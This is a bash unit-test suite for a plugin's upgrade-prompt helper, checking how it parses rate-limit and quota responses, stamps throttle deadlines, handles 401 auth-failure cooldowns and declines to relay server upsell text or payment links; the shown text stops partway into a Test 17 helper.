#!/usr/bin/env bash
# Unit tests for scripts/upgrade-prompt.sh — Hosted limit envelope handling.
#
# Exercises every branch of axonflow_handle_envelope_response +
# axonflow_throttle_active using captured envelope shapes that match the
# locked wire contract from
# axonflow-enterprise/platform/agent/community_saas_ratelimit_response.go.
#
# Each fixture body is a verbatim copy of what the agent emits — generated
# from `runtime-e2e/v1_pro_envelope_surface/EVIDENCE/<utc-ts>/envelope_body.json`
# (real wire) and the `community_saas_ratelimit_response_test.go` golden
# files. Edits to the locked envelope shape MUST flow through both that Go
# test and these fixtures.
#
# The daily-quota fixture is what a current server sends (upgrade.tier
# "HostedStarter"). The active_policies fixtures are what servers before the
# Hosted Starter rename sent (upgrade.tier "Pro", a direct payment link):
# the plugin must keep parsing both, and T14 pins that it renders them the
# same way without branching on upgrade.tier.
#
# These run on every PR (`./tests/test-hooks.sh` companion). The runtime-e2e
# harness runs against try.getaxonflow.com but requires AWS access for the
# DB-seed path, so this unit suite is the always-on safety net.

set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
PLUGIN_DIR="$(cd "$SCRIPT_DIR/.." && pwd)"
HELPER="$PLUGIN_DIR/scripts/upgrade-prompt.sh"

if [ ! -f "$HELPER" ]; then
  echo "FAIL: $HELPER not found"
  exit 1
fi
if ! command -v jq >/dev/null 2>&1; then
  echo "SKIP: jq not on PATH"
  exit 0
fi

PASS=0
FAIL=0

assert_eq() {
  local desc="$1" expected="$2" actual="$3"
  if [ "$expected" = "$actual" ]; then
    echo "  PASS: $desc"
    PASS=$((PASS + 1))
  else
    echo "  FAIL: $desc (expected '$expected', got '$actual')"
    FAIL=$((FAIL + 1))
  fi
}

assert_contains() {
  local desc="$1" haystack="$2" needle="$3"
  if echo "$haystack" | grep -qF "$needle"; then
    echo "  PASS: $desc"
    PASS=$((PASS + 1))
  else
    echo "  FAIL: $desc (expected to find '$needle' in:)"
    echo "$haystack" | head -5 | sed 's/^/    /'
    FAIL=$((FAIL + 1))
  fi
}

assert_not_contains() {
  local desc="$1" haystack="$2" needle="$3"
  if ! echo "$haystack" | grep -qF "$needle"; then
    echo "  PASS: $desc"
    PASS=$((PASS + 1))
  else
    echo "  FAIL: $desc (expected NOT to find '$needle' in:)"
    echo "$haystack" | head -5 | sed 's/^/    /'
    FAIL=$((FAIL + 1))
  fi
}

# Each test runs in a subshell that emits "PASS_INC=N FAIL_INC=N" on its
# last line; the parent reads that line and increments the running totals.
# Subshell isolation is required because:
#   - upgrade-prompt.sh's _AXONFLOW_UPGRADE_PROMPT_LOADED guard would
#     otherwise short-circuit re-sourcing (functions defined once, never
#     re-bound to a fresh XDG_CACHE_HOME).
#   - Once-per-day stamps live in $XDG_CACHE_HOME and bleed across tests
#     unless each test gets a fresh cache.
run_test() {
  local name="$1"
  shift
  echo
  echo "=== $name ==="
  local out
  out=$(
    (
      PASS=0
      FAIL=0
      "$@"
      echo "TEST_RESULT_PASS=$PASS"
      echo "TEST_RESULT_FAIL=$FAIL"
    )
  )
  # Print everything except the magic trailers so the human sees the
  # PASS/FAIL lines in real-time order.
  echo "$out" | grep -v '^TEST_RESULT_'
  local sub_pass sub_fail
  sub_pass=$(echo "$out" | awk -F= '/^TEST_RESULT_PASS=/{print $2}')
  sub_fail=$(echo "$out" | awk -F= '/^TEST_RESULT_FAIL=/{print $2}')
  PASS=$((PASS + ${sub_pass:-0}))
  FAIL=$((FAIL + ${sub_fail:-0}))
}

mk_tmp_cache() {
  local d
  d=$(mktemp -d -t axonflow-upprompt.XXXXXX)
  echo "$d"
}

mk_body_429_daily_quota() {
  cat <<'EOF'
{
  "error": "Daily request limit reached. Resets at midnight UTC.",
  "limit_type": "daily_quota",
  "tier": "Free",
  "limit": 200,
  "remaining": 0,
  "window": "daily_utc",
  "resets_at": "2099-12-31T23:59:59Z",
  "upgrade": {
    "tier": "HostedStarter",
    "wording": "Daily limit reached on Free tier (200 events). Hosted Starter replaces the daily limit with a monthly allowance. Resets at midnight UTC.",
    "compare_url": "https://getaxonflow.com/pricing/",
    "buy_url": "https://getaxonflow.com/pricing/"
  }
}
EOF
}

mk_body_403_active_policies() {
  cat <<'EOF'
{
  "error": "Free tier supports 2 active custom policies. Delete one to make room, or Pro removes the cap.",
  "limit_type": "active_policies",
  "tier": "Free",
  "limit": 2,
  "remaining": 0,
  "upgrade": {
    "tier": "Pro",
    "wording": "Free tier supports 2 active custom policies. Delete one to make room, or Pro removes the cap.",
    "compare_url": "https://getaxonflow.com/pricing/",
    "buy_url": "https://payments.example.invalid/retired-link"
  }
}
EOF
}

# JSON-RPC wrapped envelope (returned by /api/v1/mcp-server tools/call when
# enforceMCPToolGate fires writeMCPGateError — see mcp_v1_pro_tools.go).
mk_body_jsonrpc_wrapped_envelope() {
  cat <<'EOF'
{
  "jsonrpc": "2.0",
  "id": "call-1",
  "result": {
    "content": [
      {
        "type": "text",
        "text": "{\n  \"error\": \"Free tier supports 2 active custom policies. Delete one to make room, or Pro removes the cap.\",\n  \"limit_type\": \"active_policies\",\n  \"tier\": \"Free\",\n  \"limit\": 2,\n  \"remaining\": 0,\n  \"upgrade\": {\n    \"tier\": \"Pro\",\n    \"wording\": \"Free tier supports 2 active custom policies. Delete one to make room, or Pro removes the cap.\",\n    \"compare_url\": \"https://getaxonflow.com/pricing/\",\n    \"buy_url\": \"https://payments.example.invalid/retired-link\"\n  }\n}"
      }
    ],
    "isError": true
  }
}
EOF
}

mk_headers_429_with_retry_after() {
  cat <<'EOF'
HTTP/2 429
content-type: application/json
x-axonflow-tier-limit: daily_quota
x-axonflow-upgrade-url: https://getaxonflow.com/pricing/
retry-after: 3600
date: Thu, 07 May 2026 00:25:10 GMT
EOF
}

mk_headers_403_no_retry_after() {
  cat <<'EOF'
HTTP/2 403
content-type: application/json
x-axonflow-tier-limit: active_policies
x-axonflow-upgrade-url: https://getaxonflow.com/pricing/
date: Thu, 07 May 2026 00:25:10 GMT
EOF
}

mk_body_legacy_429_no_envelope() {
  # Legacy / older self-hosted stacks that haven't been updated to the
  # V1 envelope shape — body is a bare error string.
  cat <<'EOF'
{"error": "Rate limit exceeded (20 req/min). Try again shortly."}
EOF
}

# ---------------------------------------------------------------------------
# Test 1: 429 daily-quota envelope is detected, wording surfaced, throttle
# stamped from resets_at.
# ---------------------------------------------------------------------------
test_429_daily_quota() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (envelope detected)" "0" "$rc"
  assert_contains "stderr carries the plugin's own limit line" "$(cat "$stderr_out")" "AxonFlow limit reached ("
  assert_not_contains "stderr does not repeat the server's upsell wording" "$(cat "$stderr_out")" "Hosted Starter replaces the daily limit"
  assert_contains "stderr carries the envelope's upgrade link, named Hosted Starter" "$(cat "$stderr_out")" "[AxonFlow] Upgrade: https://getaxonflow.com/pricing/ (Hosted Starter)"

  # Throttle file stamped, deadline in the future.
  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file exists" "yes" "$([ -f "$tf" ] && echo yes || echo no)"
  if [ -f "$tf" ]; then
    local epoch; epoch=$(awk 'NR==1 {print $1}' "$tf")
    local now; now=$(date -u +%s)
    if [ -n "$epoch" ] && [ "$epoch" -gt "$now" ]; then
      assert_eq "deadline in the future" "yes" "yes"
    else
      assert_eq "deadline in the future" "yes" "no (epoch=$epoch now=$now)"
    fi
  fi

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 2: 403 active_policies envelope (no resets_at, no Retry-After) still
# stamps a short throttle deadline so the next call backs off briefly.
# ---------------------------------------------------------------------------
test_403_active_policies() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out
  body=$(mktemp); mk_body_403_active_policies >"$body"
  headers=$(mktemp); mk_headers_403_no_retry_after >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "403" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (envelope detected)" "0" "$rc"
  assert_contains "stderr carries the plugin's own limit line" "$(cat "$stderr_out")" "AxonFlow limit reached ("
  assert_not_contains "an older server's Pro upsell is not printed" "$(cat "$stderr_out")" "Pro"
  assert_not_contains "no upgrade line for an envelope that does not name Hosted Starter" "$(cat "$stderr_out")" "[AxonFlow] Upgrade:"
  assert_not_contains "the envelope's payment link is never printed" "$(cat "$stderr_out")" "payments.example.invalid"

  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file exists despite no resets_at" "yes" "$([ -f "$tf" ] && echo yes || echo no)"

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 3: JSON-RPC wrapped envelope (the shape returned on the MCP path
# by writeMCPGateError) is parsed via the dual-shape branch.
# ---------------------------------------------------------------------------
test_jsonrpc_wrapped_envelope() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out
  body=$(mktemp); mk_body_jsonrpc_wrapped_envelope >"$body"
  # MCP path returns 200 OK with the gate result inside JSON-RPC; the
  # helper still treats it as envelope-bearing because limit_type is
  # present in the wrapped text. Documented behaviour.
  headers=$(mktemp); mk_headers_403_no_retry_after >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "403" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (wrapped envelope detected)" "0" "$rc"
  assert_contains "stderr carries the plugin's own limit line" "$(cat "$stderr_out")" "AxonFlow limit reached ("
  assert_not_contains "an older server's Pro upsell is not printed" "$(cat "$stderr_out")" "Pro"

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 4: legacy 429 (no envelope, just bare error) — helper returns
# non-zero so caller's existing fall-open path runs unchanged. Critical
# guard: older self-hosted stacks must NOT see new behaviour.
# ---------------------------------------------------------------------------
test_legacy_429_no_envelope_preserves_behaviour() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out
  body=$(mktemp); mk_body_legacy_429_no_envelope >"$body"
  headers=$(mktemp); echo "" >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  # Any 429 is a request limit (2026-12-06): with no envelope and no
  # X-Axonflow-Tier-Limit header it is a plain rate limit. The stamp only
  # words the warning; it never lets a later call skip its check.
  assert_eq "rc == 0 (a 429 is a limit, even without the envelope)" "0" "$rc"
  local tf="$cache/axonflow/throttle-until"
  assert_contains "stamped as a plain rate limit" "$(cat "$tf" 2>/dev/null)" "rate_limited"

  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 5: non-429/403 status (e.g. 200) is rejected immediately — even
# if the body were envelope-shaped, we don't fire on success codes.
# ---------------------------------------------------------------------------
test_non_4xx_status_ignored() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "200" "$body" "$headers" 2>/dev/null
  local rc=$?
  assert_eq "rc != 0 for HTTP 200" "1" "$rc"

  axonflow_handle_envelope_response "500" "$body" "$headers" 2>/dev/null
  rc=$?
  assert_eq "rc != 0 for HTTP 500" "1" "$rc"

  rm -f "$body" "$headers"
}

# ---------------------------------------------------------------------------
# Test 6: once-per-UTC-day stamp suppresses the wording on the second
# invocation against the same envelope.
# ---------------------------------------------------------------------------
test_once_per_day_stamp() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr1 stderr2
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"
  stderr1=$(mktemp)
  stderr2=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr1"
  axonflow_handle_envelope_response "429" "$body" "$headers" 2>"$stderr2"

  assert_contains "first invocation prints the limit line" "$(cat "$stderr1")" "AxonFlow limit reached ("
  assert_not_contains "second invocation suppresses it (once-per-day)" \
    "$(cat "$stderr2")" "AxonFlow limit reached ("

  rm -f "$body" "$headers" "$stderr1" "$stderr2"
}

# ---------------------------------------------------------------------------
# Test 7: axonflow_throttle_active reflects the stamped deadline.
#   - no stamp → returns 1 (no throttle)
#   - future-epoch stamp → returns 0 (active)
#   - past-epoch stamp → returns 1 + clears the file
# ---------------------------------------------------------------------------
test_throttle_active_states() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  # shellcheck disable=SC1090
  . "$HELPER"

  # Case A: no file
  axonflow_throttle_active
  assert_eq "no stamp → throttle inactive" "1" "$?"

  # Case B: future epoch
  mkdir -p "$cache/axonflow"
  echo "9999999999 daily_quota" >"$cache/axonflow/throttle-until"
  axonflow_throttle_active
  assert_eq "future epoch → throttle active" "0" "$?"

  # Case C: past epoch — should clear the file
  echo "1 daily_quota" >"$cache/axonflow/throttle-until"
  axonflow_throttle_active
  assert_eq "past epoch → throttle inactive" "1" "$?"
  assert_eq "past-epoch stamp file cleared" "no" \
    "$([ -f "$cache/axonflow/throttle-until" ] && echo yes || echo no)"
}

# ---------------------------------------------------------------------------
# Test 7b: axonflow_throttle_reason returns the stamp's reason field
# (#2944 — pre-tool-check.sh keys its fail-closed-with-token deny on
# reason == "auth_failure"; a quota reason must NEVER trigger it).
#   - no stamp → empty
#   - "epoch auth_failure" stamp → auth_failure
#   - "epoch daily_quota" stamp → daily_quota
#   - legacy one-field stamp (epoch only, pre-1.6) → empty (graceful)
# ---------------------------------------------------------------------------
test_throttle_reason_field() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  # shellcheck disable=SC1090
  . "$HELPER"

  assert_eq "no stamp → empty reason" "" "$(axonflow_throttle_reason)"

  mkdir -p "$cache/axonflow"
  echo "9999999999 auth_failure" >"$cache/axonflow/throttle-until"
  assert_eq "auth_failure stamp → auth_failure" "auth_failure" "$(axonflow_throttle_reason)"

  echo "9999999999 daily_quota" >"$cache/axonflow/throttle-until"
  assert_eq "quota stamp → daily_quota (never auth_failure)" "daily_quota" "$(axonflow_throttle_reason)"

  echo "9999999999" >"$cache/axonflow/throttle-until"
  assert_eq "legacy one-field stamp → empty reason (graceful)" "" "$(axonflow_throttle_reason)"
}

# ---------------------------------------------------------------------------
# Test 8: helper writes nothing to stdout (stdout is reserved for the
# hook protocol; any byte breaks the parser).
# ---------------------------------------------------------------------------
test_no_stdout_bytes() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stdout_out
  body=$(mktemp); mk_body_429_daily_quota >"$body"
  headers=$(mktemp); mk_headers_429_with_retry_after >"$headers"
  stdout_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_envelope_response "429" "$body" "$headers" >"$stdout_out" 2>/dev/null
  local size; size=$(wc -c <"$stdout_out" | tr -d ' ')
  assert_eq "stdout is empty" "0" "$size"

  rm -f "$body" "$headers" "$stdout_out"
}

# ---------------------------------------------------------------------------
# Test 9: HTTP 401 auth-failure handling — stamps a 5-minute throttle so the
# next hook fire short-circuits locally, emits a credential-refresh nudge,
# and writes nothing to stdout. Closes axonflow-enterprise#2275 (716 × 401
# in 24h from one source IP — a tight retry loop with no back-off).
# ---------------------------------------------------------------------------
test_401_auth_failure_stamps_throttle() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr_out stdout_out
  body=$(mktemp); echo '{"error":"unauthorized"}' >"$body"
  headers=$(mktemp); echo "" >"$headers"
  stderr_out=$(mktemp)
  stdout_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  local before; before=$(date -u +%s)
  axonflow_handle_auth_failure "401" "$body" "$headers" >"$stdout_out" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (401 detected)" "0" "$rc"
  assert_eq "stdout is empty" "0" "$(wc -c <"$stdout_out" | tr -d ' ')"
  assert_contains "stderr names HTTP 401 + pause window" "$(cat "$stderr_out")" \
    "Authentication failed (HTTP 401) against the AxonFlow agent. Requests are paused for 5 minutes; governed tool calls remain blocked."
  assert_contains "stderr points to dashboard for credential refresh" "$(cat "$stderr_out")" \
    "https://getaxonflow.com/dashboard"

  # Throttle file stamped with auth_failure limit type + deadline ~ now+300.
  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file exists" "yes" "$([ -f "$tf" ] && echo yes || echo no)"
  if [ -f "$tf" ]; then
    local epoch limit_type
    epoch=$(awk 'NR==1 {print $1}' "$tf")
    limit_type=$(awk 'NR==1 {print $2}' "$tf")
    assert_eq "limit_type == auth_failure" "auth_failure" "$limit_type"
    # Deadline must be within [before+295, before+305] to allow for clock
    # ticks during the call without admitting drift outside the spec.
    local lower=$((before + 295))
    local upper=$((before + 305))
    if [ -n "$epoch" ] && [ "$epoch" -ge "$lower" ] && [ "$epoch" -le "$upper" ]; then
      assert_eq "deadline ~ now+300s (5min cooldown)" "yes" "yes"
    else
      assert_eq "deadline ~ now+300s (5min cooldown)" "yes" \
        "no (epoch=$epoch lower=$lower upper=$upper)"
    fi
  fi

  # axonflow_throttle_active observes the stamp.
  axonflow_throttle_active
  assert_eq "axonflow_throttle_active picks up the 401 stamp" "0" "$?"

  rm -f "$body" "$headers" "$stderr_out" "$stdout_out"
}

# ---------------------------------------------------------------------------
# Test 10: non-401 status codes do NOT trigger axonflow_handle_auth_failure.
# Confirms the function is scoped to the exact code, not any 4xx. This is
# the boundary that keeps the envelope handler in charge of 403 / 429.
# ---------------------------------------------------------------------------
test_non_401_auth_failure_ignored() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers
  body=$(mktemp); echo '{"error":"unauthorized"}' >"$body"
  headers=$(mktemp); echo "" >"$headers"

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_auth_failure "200" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for HTTP 200" "1" "$?"

  axonflow_handle_auth_failure "403" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for HTTP 403 (envelope handler owns this)" "1" "$?"

  axonflow_handle_auth_failure "429" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for HTTP 429 (envelope handler owns this)" "1" "$?"

  axonflow_handle_auth_failure "500" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for HTTP 500" "1" "$?"

  axonflow_handle_auth_failure "" "$body" "$headers" 2>/dev/null
  assert_eq "rc != 0 for empty http_code" "1" "$?"

  # Throttle file MUST NOT be stamped on any non-401 path.
  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file NOT stamped on non-401 paths" "no" \
    "$([ -f "$tf" ] && echo yes || echo no)"

  rm -f "$body" "$headers"
}

# ---------------------------------------------------------------------------
# Test 11: auth-failure prompt is once-per-UTC-day (independent of the
# tier-limit prompt stamp).
# ---------------------------------------------------------------------------
test_401_once_per_day_stamp() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  local body headers stderr1 stderr2
  body=$(mktemp); echo '{"error":"unauthorized"}' >"$body"
  headers=$(mktemp); echo "" >"$headers"
  stderr1=$(mktemp)
  stderr2=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  axonflow_handle_auth_failure "401" "$body" "$headers" 2>"$stderr1"
  axonflow_handle_auth_failure "401" "$body" "$headers" 2>"$stderr2"

  assert_contains "first 401 prints credential-refresh nudge" "$(cat "$stderr1")" \
    "Authentication failed (HTTP 401)"
  assert_not_contains "second 401 suppresses nudge (once-per-day)" \
    "$(cat "$stderr2")" "Authentication failed (HTTP 401)"

  rm -f "$body" "$headers" "$stderr1" "$stderr2"
}

# ---------------------------------------------------------------------------
# Test 12: AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS env override is honored
# (canonical name shared with the cursor + claude plugins). The default
# remains 300s when the env var is unset; this test exercises the override
# path so the codex plugin stays tunable for testing/tuning.
#
# Mutation-test recipe (manual): comment out the
#   cooldown="${AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS:-300}"
# line so cooldown falls back to 300 — this test fails at the deadline
# assertion (deadline lands ~now+300s, not ~now+1s).
# ---------------------------------------------------------------------------
test_401_env_override_cooldown() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"
  export AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS=1

  local body headers stderr_out
  body=$(mktemp); echo '{"error":"unauthorized"}' >"$body"
  headers=$(mktemp); echo "" >"$headers"
  stderr_out=$(mktemp)

  # shellcheck disable=SC1090
  . "$HELPER"

  local before; before=$(date -u +%s)
  axonflow_handle_auth_failure "401" "$body" "$headers" 2>"$stderr_out"
  local rc=$?

  assert_eq "rc == 0 (401 detected with env override)" "0" "$rc"

  local tf="$cache/axonflow/throttle-until"
  assert_eq "throttle file exists" "yes" "$([ -f "$tf" ] && echo yes || echo no)"
  if [ -f "$tf" ]; then
    local epoch
    epoch=$(awk 'NR==1 {print $1}' "$tf")
    # Deadline should be ~ before+1 (allow ±2s for clock ticks during the
    # call). The mutation gate is wide: default-cooldown (300) lands at
    # before+300, far outside any sane tolerance.
    local lower=$((before - 1))
    local upper=$((before + 3))
    if [ -n "$epoch" ] && [ "$epoch" -ge "$lower" ] && [ "$epoch" -le "$upper" ]; then
      assert_eq "deadline ~ now+1s (env override honored)" "yes" "yes"
    else
      assert_eq "deadline ~ now+1s (env override honored)" "yes" \
        "no (epoch=$epoch lower=$lower upper=$upper)"
    fi
  fi

  unset AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS
  rm -f "$body" "$headers" "$stderr_out"
}

# ---------------------------------------------------------------------------
# Test 13: malformed AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS overrides fall
# back to 300s — a typo in the env var must NOT silently disable the
# back-off (which is the bug-class that motivated the 401 throttle in the
# first place). Covers: non-integer, negative, zero.
# ---------------------------------------------------------------------------
test_401_env_override_malformed_falls_back_to_default() {
  local cache; cache=$(mk_tmp_cache)
  trap "rm -rf '$cache'" EXIT
  export XDG_CACHE_HOME="$cache"

  # shellcheck disable=SC1090
  . "$HELPER"

  local body headers
  body=$(mktemp); echo '{"error":"unauthorized"}' >"$body"
  headers=$(mktemp); echo "" >"$headers"

  for bad_value in "abc" "-5" "0"; do
    rm -f "$cache/axonflow/throttle-until"
    export AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS="$bad_value"
    local before; before=$(date -u +%s)
    axonflow_handle_auth_failure "401" "$body" "$headers" 2>/dev/null
    local tf="$cache/axonflow/throttle-until"
    if [ -f "$tf" ]; then
      local epoch
      epoch=$(awk 'NR==1 {print $1}' "$tf")
      local lower=$((before + 295))
      local upper=$((before + 305))
      if [ -n "$epoch" ] && [ "$epoch" -ge "$lower" ] && [ "$epoch" -le "$upper" ]; then
        assert_eq "malformed='$bad_value' falls back to 300s" "yes" "yes"
      else
        assert_eq "malformed='$bad_value' falls back to 300s" "yes" \
          "no (epoch=$epoch lower=$lower upper=$upper)"
      fi
    else
      assert_eq "throttle stamped for malformed='$bad_value'" "yes" "no"
    fi
  done

  unset AXONFLOW_AUTH_FAILURE_COOLDOWN_SECONDS
  rm -f "$body" "$headers"
}


# ---------------------------------------------------------------------------
# Test 14: the prompt never repeats server upsell text. Every envelope gets
# the plugin's own neutral limit line; only an envelope whose upgrade.tier
# is "HostedStarter" also gets an upgrade line, which always points at the
# public pricing page, never the envelope's buy_url or compare_url. An
# older server's "Pro" envelope gets no upgrade line at all.
# ---------------------------------------------------------------------------
mk_body_tier() { # <upgrade.tier> <buy_url> <compare_url>
  jq -n --arg t "$1" --arg b "$2" --arg c "$3" '{
    error: "Daily request limit reached. Resets at midnight UTC.",
    limit_type: "daily_quota", tier: "Free", limit: 200, remaining: 0,
    window: "daily_utc", resets_at: "2099-12-31T23:59:59Z",
    upgrade: {tier: $t, wording: "SERVER-UPSELL-TEXT Pro removes the cap.",
              compare_url: $c, buy_url: $b}}'
}
prompt_for() { # <upgrade.tier> <buy_url> <compare_url>: the stderr a fresh shell prints
  local cache body out
  cache=$(mk_tmp_cache)
  body=$(mktemp); mk_body_tier "$1" "$2" "$3" >"$body"
  out=$(XDG_CACHE_HOME="$cache" bash -c '. "$1"; axonflow_handle_envelope_response 429 "$2" /dev/null' _ "$HELPER" "$body" 2>&1 >/dev/null)
  rm -rf "$cache" "$body"
  printf '%s' "$out"
}
test_tier_gates_the_upgrade_line() {
  local out
  out=$(prompt_for Pro "https://payments.example.invalid/retired-link" "https://getaxonflow.com/pricing/")
  assert_contains "Pro envelope: the plugin's own limit line" "$out" "AxonFlow limit reached ("
  assert_not_contains "Pro envelope: no server upsell text" "$out" "SERVER-UPSELL-TEXT"
  assert_not_contains "Pro envelope: no upgrade line" "$out" "[AxonFlow] Upgrade:"
  assert_not_contains "Pro envelope: no Pro text" "$out" "Pro"
  assert_not_contains "Pro envelope: no payment link" "$out" "payments.example.invalid"

  out=$(prompt_for HostedStarter "https://example.invalid/buy" "https://example.invalid/compare")
  assert_not_contains "HostedStarter envelope: no server upsell text" "$out" "SERVER-UPSELL-TEXT"
  assert_contains "HostedStarter envelope: upgrade line points at the public pricing page" "$out" "[AxonFlow] Upgrade: https://getaxonflow.com/pricing/ (Hosted Starter)"
  assert_not_contains "HostedStarter envelope: the envelope's buy_url is not relayed" "$out" "example.invalid/buy"
  assert_not_contains "HostedStarter envelope: the envelope's compare_url is not relayed" "$out" "example.invalid/compare"
  assert_contains "HostedStarter envelope: names when the limit resets" "$out" "2099-12-31T23:59:59Z"

  out=$(prompt_for HostedStarter "https://payments.example.invalid/retired-link" "https://example.invalid/compare")
  assert_contains "with a payment-link buy_url: still the public pricing page" "$out" "[AxonFlow] Upgrade: https://getaxonflow.com/pricing/ (Hosted Starter)"
  assert_not_contains "payment-link buy_url is never printed" "$out" "payments.example.invalid"

  out=$(prompt_for HostedStarter "https://payments.example.invalid/retired-link" "")
  assert_contains "with a payment-link buy_url and no compare_url: the public pricing page" "$out" "[AxonFlow] Upgrade: https://getaxonflow.com/pricing/ (Hosted Starter)"
}

# ---------------------------------------------------------------------------
# Test 15: an envelope with no wording and no links gets the plugin's own
# text and the pricing page, and sells no Pro plan, price or licence token.
# ---------------------------------------------------------------------------
test_fallback_text_names_hosted_starter() {
  local cache body out
  cache=$(mk_tmp_cache)
  body=$(mktemp)
  echo '{"limit_type":"daily_quota","tier":"Free","upgrade":{"tier":"HostedStarter"}}' >"$body"
  out=$(XDG_CACHE_HOME="$cache" bash -c '. "$1"; axonflow_handle_envelope_response 429 "$2" /dev/null' _ "$HELPER" "$body" 2>&1 >/dev/null)
  assert_contains "fallback limit line" "$out" "AxonFlow limit reached ("
  assert_contains "fallback link is the pricing page" "$out" "[AxonFlow] Upgrade: https://getaxonflow.com/pricing/ (Hosted Starter)"
  assert_not_contains "fallback text says nothing about Pro" "$out" "Pro"
  assert_not_contains "fallback text names no price" "$out" '$'
  rm -rf "$cache" "$body"
}

# ---------------------------------------------------------------------------
# Test 16: no limit text the hooks show names a tier, a retired Pro plan or a
# licence token (2026-12-06: a paid tenant meets these limits too), and the
# old block / alert reasons are gone (the calls run degraded on Hosted).
# ---------------------------------------------------------------------------
test_limit_reasons_name_hosted_starter() {
  # shellcheck disable=SC1090
  . "$HELPER"
  # shellcheck disable=SC1091
  . "$(dirname "$HELPER")/lib/degraded-mode.sh"
  assert_eq "no Free-tier deny reason remains" "" "${AXONFLOW_LIMIT_DENY_REASON:-}"
  assert_eq "no Free-tier post alert remains" "" "${AXONFLOW_LIMIT_POST_ALERT:-}"
  local r t
  for t in per_minute daily_quota monthly_governed_events rate_limited; do
    for r in "$(axonflow_limit_message "$t" "")" "$(axonflow_limit_reminder "$t" "")"; do
      assert_not_contains "limit text ($t) has no tier wording" "$r" "Free"
      assert_not_contains "limit text ($t) says nothing about Pro" "$r" "Pro "
      assert_not_contains "limit text ($t) says nothing about a licence token" "$r" "license"
    done
  done
}

# ---------------------------------------------------------------------------
# Test 17: a Hosted envelope that names the plan prints one plan-named line
# (the plan, the limit, when governance resumes, the upgrade link), keeps the
# sanitised values for the hook's warning, and the warning names the plan.
# ---------------------------------------------------------------------------
run_envelope() { # <cache> <mode> <status> <body file>: stderr of the handler, then the plan values on stdout
